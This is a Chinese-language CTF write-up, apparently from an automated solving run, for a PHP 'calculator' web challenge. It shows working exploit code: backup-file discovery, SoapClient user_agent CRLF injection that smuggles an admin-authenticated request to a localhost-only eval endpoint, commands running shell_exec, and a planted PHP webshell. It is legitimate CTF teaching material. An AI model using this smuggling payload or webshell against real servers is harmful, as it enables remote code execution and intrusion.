---
title: 源码备份 + SoapClient user_agent CRLF：把 localhost-only 计算器变成 admin eval
category: web
source_run: run-0047
date: 2026-12-13
tags: [SSRF, SoapClient, CRLF, 请求走私, 源码备份, PHP, eval]
---

## 题目特征

一个「计算器网站」的 Web 题。首页只有一句话：

```
Maybe you should check check some place in my website
```

任意不存在的路径都返回 **200 + 同一段 53 B 的首页回声**（软 404），所以按状态码做目录
扫描会全命中。真正的入口是源码备份 `/www.zip`（1227 B）；另外 `/source.php` 是 169 B 的
nginx 404 模板，不是源码。

源码里有两个文件值得看：

- `h4d333333.php`：取 `location`（GET）和 `user`（POST），构造
  `new SoapClient(null, [... "user_agent" => $user . "'s Chrome"])`，调用
  `$client->calculator()`，最后 `echo file_get_contents("result")`。
- `calculator.php`：只接受 `REMOTE_ADDR === 127.0.0.1`；`Authorization` 里是硬编码的
  admin 口令时走**无过滤** `eval("return $expression;")`，普通用户才受
  `^[0-9+\-*/]+$` 限制；结果写入 `result` 文件。

所以题目的卡点不是「怎么 SSRF 到 127.0.0.1」——`location` 已经让你随便填——而是
**怎么让内层请求带上 admin 的 `Authorization` 头**。答案在 SoapClient 的 `user_agent`：
它不过滤 CRLF，可以注入一条完整的第二条 HTTP 请求。

## 关键步骤

### 1. 先找源码，不要盲打 SSRF

```bash
export https_proxy=http://127.0.0.1:7897 http_proxy=http://127.0.0.1:7897
H='http://<CHALLENGE_HOST>'

# 软 404 基线：随机路径与首页同体积
curl -sS -o /tmp/base -w '%{http_code} %{size_download}\n' "$H/zzz-$RANDOM"
curl -sS -o /tmp/index -w '%{http_code} %{size_download}\n' "$H/"

# 按体积/hash 找备份，不看状态码
for p in www.zip backup.zip source.php index.php.bak .git/HEAD robots.txt; do
  curl -sS -o /tmp/r -w "$p %{http_code} %{size_download}\n" "$H/$p"
done
unzip -o www.zip -d www_src
```

本题只有 `/www.zip` 是 1227 B，其余是 53 B（首页回声）或 169 B（nginx 404）。

### 2. 本地抓一次 SoapClient 的原始请求

不要凭想象拼头部。起一个 listener，用最小 SoapClient 脚本把请求原样打出来：

```python
# lab/listener.py
import socket
s = socket.socket(); s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
s.bind(("127.0.0.1", 9090)); s.listen(1)
c, _ = s.accept(); c.settimeout(2)
data = b""
try:
    while True:
        b = c.recv(65536)
        if not b: break
        data += b
except Exception:
    pass
print(data.decode("latin-1"))
```

```php
<?php
// lab/soap_test.php
$user = $_POST['user'] ?? 'stranger';
$client = new SoapClient(null, [
    'location' => 'http://127.0.0.1:9090/',
    'uri' => 'hahaha',
    'login' => 'guest',
    'password' => '<GUEST_PASS>',
    'user_agent' => $user . "'s Chrome",
]);
$client->calculator();
```

抓到的请求里要注意三件事：`User-Agent` 在头部的位置、`'s Chrome` 后缀、SoapClient 自带
的 `Authorization: Basic <guest>`。最后一条很重要：它证明「只改 location 不够」，内层
默认是 guest。

### 3. 用 `Content-Length: 0` 结束第一条请求，再拼第二条

```python
auth = base64.b64encode(b"<ADMIN_USER>:<ADMIN_PASS>").decode()
body = "expression=" + urllib.parse.quote(php_code, safe="")

smuggled = (
    "POST /calculator.php HTTP/1.1\r\n"
    "Host: 127.0.0.1\r\n"
    f"Authorization: Basic {auth}\r\n"
    "Content-Type: application/x-www-form-urlencoded\r\n"
    f"Content-Length: {len(body)}\r\n"
    "\r\n"
    f"{body}"
)
user = "\r\nContent-Length: 0\r\n\r\n" + smuggled
```

外层请求：

```
POST /h4d333333.php?location=http://127.0.0.1/calculator.php
user=<上面的 user>
```

第一条 SOAP 请求被 `Content-Length: 0` 提前结束；第二条由服务器本机发出，
`REMOTE_ADDR` 自然是 `127.0.0.1`，admin 分支命中，`eval` 执行 `$expression`，返回值写入
`result`。`Content-Length` 只算 `expression=...`，不能把 `'s Chrome` 或后面残留的 SOAP
头算进去。

### 4. 两段式读回结果

`h4d333333.php` 的 `echo file_get_contents("result")` 是免费的 exfil 通道，但它和走私
请求有竞态：第一次外层请求可能先读到旧值。可靠做法是等 1–2 秒，再发一次普通外层请求：

```
POST /h4d333333.php?location=http://127.0.0.1/
user=x
```

这次外层页面的 `file_get_contents("result")` 就会把内层 `eval` 的输出读回来。需要反复
交互时，让 expression 写一个 webshell，再直接请求它。

## 可复用命令

```bash
# 外层代理；内层 127.0.0.1 由服务器自己发，不要加代理
export https_proxy=http://127.0.0.1:7897 http_proxy=http://127.0.0.1:7897
H='http://<CHALLENGE_HOST>'

# 软 404 基线 + 备份发现
curl -sS -o /tmp/base -w '%{http_code} %{size_download}\n' "$H/zzz-$RANDOM"
for p in www.zip backup.zip source.php index.php.bak .git/HEAD; do
  curl -sS -o /tmp/r -w "$p %{http_code} %{size_download}\n" "$H/$p"
done

# 本地看 SoapClient 原始请求
python3 lab/listener.py > lab/request_dump.txt &
php lab/soap_test.php

# 走私 + 读回（脚本见 ctf-kb run-0047 的 exploit.py 结构）
python3 exploit.py "shell_exec('id; cat /flag')"

# webshell 变体
python3 exploit_ssrf.py "file_put_contents('sh.php','<?php system(\$_GET[0]);?>')"
curl -sS "$H/sh.php?0=id"
```

## 踩坑 / 失败路径

- **直连靶站**：`challenge.ctfplus.cn` 在本机直连 80/443/8080 全超时（curl exit 28），
  必须走 `127.0.0.1:7897`；但内层 `127.0.0.1` 是服务器本机请求，不能也塞代理。
- **软 404 按状态码扫**：所有路径都 200，必须比体积/hash；本题 53 B 是首页回声，
  1227 B 才是 `/www.zip`，169 B 是 nginx 404。
- **只注入 Authorization 头**：不带完整第二条请求时，外层 200 但 body 空；第一条仍是
  SOAP，没有 `expression`，必须走私一条完整的 POST。
- **Content-Length 算错**：`'s Chrome` 后缀和 SoapClient 后续头部是 body 之外的残留
  字节；把 `len(body)` 写成整个 `user` 的长度会让 eval 收到坏表达式。
- **`location` 端口写错**：本题内层是 80；写成外层代理端口或容器端口都打不到
  `calculator.php`。
- **以为 admin 口令要爆破**：源码里是硬编码的，读 `/www.zip` 就能拿到；不要浪费时间
  猜口令。

相关方法：[[Web-从信号到入口]]（源码/备份发现、SSRF 入口路由）。
